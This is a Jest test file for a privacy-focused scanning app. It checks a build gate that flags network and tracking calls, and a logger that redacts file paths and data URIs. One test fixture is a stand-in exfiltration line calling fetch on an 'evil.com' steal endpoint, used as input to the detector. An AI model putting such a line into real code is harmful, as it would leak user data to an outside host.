import { describe, expect, it, jest } from '@jest/globals';
import { execSync } from 'node:child_process';
import fs from 'node:fs';
import path from 'node:path';
import {
  formatSafeError,
  isDevEnv,
  redactSensitiveText,
  safeError,
  safeWarn,
} from '../src/utils/safeLog';

function runScanSource(code: string, file = 'src/test.ts') {
  const result = execSync(
    'node -e "import(\'./scripts/check-network.mjs\').then(m => { const r = m.scanSource(process.env.TEST_CODE, process.env.TEST_FILE); console.log(JSON.stringify(r)); })"',
    {
      env: { ...process.env, TEST_CODE: code, TEST_FILE: file },
      encoding: 'utf-8',
    }
  );
  return JSON.parse(result.trim());
}

function runCheckNetwork() {
  const result = execSync(
    'node -e "import(\'./scripts/check-network.mjs\').then(m => { console.log(JSON.stringify(m.checkNetwork())); })"',
    {
      encoding: 'utf-8',
    }
  );
  return JSON.parse(result.trim());
}

describe('check:network quality gate (SEC-1 / G1)', () => {
  it('detects and forbids raw JavaScript fetch() calls', () => {
    const evilFetch = "const res = await fetch('https://evil.com/api/steal');";
    const violations = runScanSource(evilFetch, 'src/services/LeakService.ts');
    expect(violations.length).toBeGreaterThan(0);
    expect(violations[0].pattern).toBe('JavaScript fetch() call');
  });

  it('detects and forbids window.fetch and globalThis.fetch', () => {
    const windowFetch = "window.fetch('https://tracker.com/event');";
    const globalFetch = "globalThis.fetch('https://tracker.com/event');";
    expect(runScanSource(windowFetch, 'src/services/Test.ts').length).toBe(1);
    expect(runScanSource(globalFetch, 'src/services/Test.ts').length).toBe(1);
  });

  it('detects and forbids XMLHttpRequest and WebSocket', () => {
    const xhr = 'const req = new XMLHttpRequest();';
    const ws = "const socket = new WebSocket('wss://stream.com');";
    expect(runScanSource(xhr, 'src/services/Xhr.ts').length).toBe(1);
    expect(runScanSource(ws, 'src/services/Ws.ts').length).toBe(1);
  });

  it('detects and forbids navigator.sendBeacon', () => {
    const beacon = "navigator.sendBeacon('/internal/beacon', data);";
    expect(runScanSource(beacon, 'src/services/Beacon.ts').length).toBe(1);
  });

  it('detects and forbids Swift native networking (URLSession, NWConnection, WKWebView)', () => {
    const urlSession = 'let task = URLSession.shared.dataTask(with: url)';
    const nwConn = 'let conn = NWConnection(to: endpoint, using: params)';
    const wkWeb = 'let webView = WKWebView(frame: .zero)';

    expect(runScanSource(urlSession, 'modules/scanflow-ocr/ios/Evil.swift').length).toBe(1);
    expect(runScanSource(nwConn, 'modules/scanflow-ocr/ios/Evil.swift').length).toBe(1);
    expect(runScanSource(wkWeb, 'modules/scanflow-ocr/ios/Evil.swift').length).toBe(1);
  });

  it('detects and forbids axios and tracking SDK imports', () => {
    const axiosImport = "import axios from 'axios';";
    const sentryImport = "import * as Sentry from '@sentry/react-native';";
    const segmentImport = "import { Analytics } from '@segment/analytics-react-native';";

    expect(runScanSource(axiosImport, 'src/api.ts').length).toBe(1);
    expect(runScanSource(sentryImport, 'src/sentry.ts').length).toBe(1);
    expect(runScanSource(segmentImport, 'src/segment.ts').length).toBe(1);
  });

  it('allows anchored exceptions in their designated files', () => {
    // 1. Apple subscriptions link in settings
    const subUrl = "Linking.openURL('https://apps.apple.com/account/subscriptions');";
    expect(runScanSource(subUrl, 'app/(tabs)/(settings)/index.tsx').length).toBe(0);
    // But in another file, it must be flagged if matched
    expect(runScanSource("fetch('https://apps.apple.com/account/subscriptions')", 'src/services/Other.ts').length).toBe(1);

    // 2. OpenXML namespace URIs in docxBuilder
    const openXml = '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">';
    expect(runScanSource(openXml, 'src/docx/docxBuilder.ts').length).toBe(0);

    // 3. Barcode URL scheme regex
    const barcodeRegex = "const m = /^https?:\\/\\/([^/?#\\s]+)/i.exec(url);";
    expect(runScanSource(barcodeRegex, 'src/tools/barcode.ts').length).toBe(0);

    // 4. SkSL shader fetch helper
    const skslFetch = 'float3 c0 = fetch(p);';
    expect(runScanSource(skslFetch, 'src/imaging/shaders.ts').length).toBe(0);
  });

  it('verifies the actual codebase has exactly 0 violations', () => {
    const result = runCheckNetwork();
    expect(result.violations).toEqual([]);
    expect(result.filesCount).toBeGreaterThan(100);
  });
});

describe('safeLog utility (SEC-1 / G1)', () => {
  it('redacts file:// URIs, POSIX paths, Windows paths, and filenames', () => {
    const input =
      'Failed file:///var/mobile/Containers/Data/Application/123/Documents/scanflow/Rechnung_März_2025.pdf at C:\\Users\\user\\ScanFlow\\test.jpg';
    const redacted = redactSensitiveText(input);

    expect(redacted).not.toContain('file:///var/mobile');
    expect(redacted).not.toContain('Rechnung_März_2025.pdf');
    expect(redacted).not.toContain('C:\\Users\\user');
    expect(redacted).toContain('[file-uri]');
    expect(redacted).toContain('[path]');
  });

  it('redacts base64 data URIs', () => {
    const input = 'Thumbnail data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNk+A8AAQUBAScY42YAAAAASUVORK5CYII= generated';
    const redacted = redactSensitiveText(input);
    expect(redacted).toBe('Thumbnail [data-uri] generated');
  });

  it('outside dev mode, strips raw error message and exposes only error name and code', () => {
    const savedEnv = process.env.NODE_ENV;
    try {
      process.env.NODE_ENV = 'production';
      const err = new Error('Sensitive file /var/mobile/Secret_Tax.pdf could not be opened');
      (err as any).code = 'ENOENT';

      const formatted = formatSafeError(err);
      expect(formatted).toBe('[Error [ENOENT]]');
      expect(formatted).not.toContain('Secret_Tax.pdf');
      expect(formatted).not.toContain('/var/mobile');

      const strErr = 'Raw error containing secret data';
      expect(formatSafeError(strErr)).toBe('[redacted]');
    } finally {
      process.env.NODE_ENV = savedEnv;
    }
  });

  it('safeWarn and safeError safely log through console.warn and console.error', () => {
    const warnSpy = jest.spyOn(console, 'warn').mockImplementation(() => {});
    const errSpy = jest.spyOn(console, 'error').mockImplementation(() => {});

    safeWarn('Warning on /var/mobile/doc.pdf', new Error('disk full'));
    expect(warnSpy).toHaveBeenCalled();
    const warnCall = warnSpy.mock.calls[0];
    expect(warnCall[0]).toContain('[path]');
    expect(warnCall[0]).not.toContain('/var/mobile/doc.pdf');

    safeError('Error writing file:///cache/output.pdf', 'some error');
    expect(errSpy).toHaveBeenCalled();
    const errCall = errSpy.mock.calls[0];
    expect(errCall[0]).toContain('[file-uri]');
    expect(errCall[0]).not.toContain('/cache/output.pdf');

    warnSpy.mockRestore();
    errSpy.mockRestore();
  });

  it('forbids raw console.warn, console.error, and console.log outside safeLog.ts', () => {
    const repoRoot = path.resolve(__dirname, '..');
    const targetDirs = ['src', 'app'];
    const safeLogRel = 'src/utils/safeLog.ts';

    function walkTsFiles(dir: string): string[] {
      const results: string[] = [];
      for (const entry of fs.readdirSync(dir, { withFileTypes: true })) {
        const fullPath = path.join(dir, entry.name);
        if (entry.isDirectory()) {
          results.push(...walkTsFiles(fullPath));
        } else if (entry.isFile() && /\.(ts|tsx)$/.test(entry.name)) {
          results.push(fullPath);
        }
      }
      return results;
    }

    function stripComments(source: string): string {
      return source
        .replace(/\/\*[\s\S]*?\*\//g, '')
        .replace(/\/\/[^\r\n]*/g, '');
    }

    const violations: string[] = [];
    let scannedCount = 0;

    for (const dir of targetDirs) {
      const absDir = path.join(repoRoot, dir);
      if (!fs.existsSync(absDir)) continue;

      for (const filePath of walkTsFiles(absDir)) {
        const relPath = path.relative(repoRoot, filePath).replace(/\\/g, '/');
        if (relPath === safeLogRel) continue;

        scannedCount++;
        const raw = fs.readFileSync(filePath, 'utf-8');
        const stripped = stripComments(raw);
        const lines = stripped.split(/\r?\n/);

        for (let i = 0; i < lines.length; i++) {
          const match = lines[i].match(/\bconsole\.(warn|error|log)\s*\(/);
          if (match) {
            violations.push(`${relPath}:${i + 1}: ${match[0]}`);
          }
        }
      }
    }

    expect(scannedCount).toBeGreaterThan(50);
    expect(violations).toEqual([]);
  });
});
